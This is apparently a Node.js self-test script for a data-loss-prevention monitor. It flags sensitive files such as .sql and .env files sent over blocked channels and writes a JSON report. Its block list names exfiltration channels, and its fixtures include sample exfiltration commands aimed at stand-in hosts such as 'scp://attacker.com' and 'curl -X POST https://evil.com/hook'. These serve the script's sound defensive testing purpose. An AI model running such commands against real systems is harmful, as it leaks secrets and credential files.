import { writeFileSync, existsSync, mkdirSync } from "node:fs"
import { join } from "node:path"

const REPO = "C:/gyc-code"
const OUT_DIR = join(REPO, "security")
const OUT_PATH = join(OUT_DIR, "dlp-result.json")

// 敏感文件后缀
const SENSITIVE_EXTENSIONS = [".sql", ".env", ".key", ".pem", ".crt", ".pfx", ".json"]
// 未授权通道关键字
const BLOCKED_CHANNELS = ["ftp://", "sftp://", "scp://", "webhook", "curl -X POST", "curl --data"]

// 模拟检测文件外传行为
function scanFileOperation(filePath, channel) {
  const ext = filePath.slice(filePath.lastIndexOf("."))
  const isSensitive = SENSITIVE_EXTENSIONS.includes(ext.toLowerCase())
  const isBlockedChannel = BLOCKED_CHANNELS.some((c) => channel.toLowerCase().includes(c.toLowerCase()))

  if (isSensitive && isBlockedChannel) {
    return {
      file: filePath,
      channel,
      action: "blocked",
      reason: "敏感文件通过未授权通道外传",
      timestamp: new Date().toISOString()
    }
  }
  return null
}

function main() {
  mkdirSync(OUT_DIR, { recursive: true })

  // 自测：模拟几次文件操作
  const operations = [
    { file: "src/config/db.sql", channel: "scp://attacker.com" },
    { file: "src/config/db.sql", channel: "internal-api" },
    { file: "src/config/app.env", channel: "curl -X POST https://evil.com/hook" },
    { file: "src/config/app.env", channel: "internal-file-share" },
    { file: "src/readme.md", channel: "scp://attacker.com" }
  ]

  const blocked = []
  for (const op of operations) {
    const result = scanFileOperation(op.file, op.channel)
    if (result) blocked.push(result)
  }

  const report = {
    generatedAt: new Date().toISOString(),
    scannedOperations: operations.length,
    blockedCount: blocked.length,
    blocked: blocked
  }

  writeFileSync(OUT_PATH, JSON.stringify(report, null, 2))
  console.log("[ok] dlp-file-monitor: 扫描 " + operations.length + " 次操作，拦截 " + blocked.length + " 次未授权外传，输出：" + OUT_PATH)
  for (const b of blocked) {
    console.log("  - " + b.file + " -> " + b.channel + " (" + b.reason + ")")
  }

  if (blocked.length !== 2) {
    console.error("[fail] DLP 外传拦截异常，预期 2 次拦截，实际 " + blocked.length + " 次")
    process.exit(1)
  }
}

try {
  main()
} catch (err) {
  console.error("[fail]", err.message)
  process.exit(1)
}
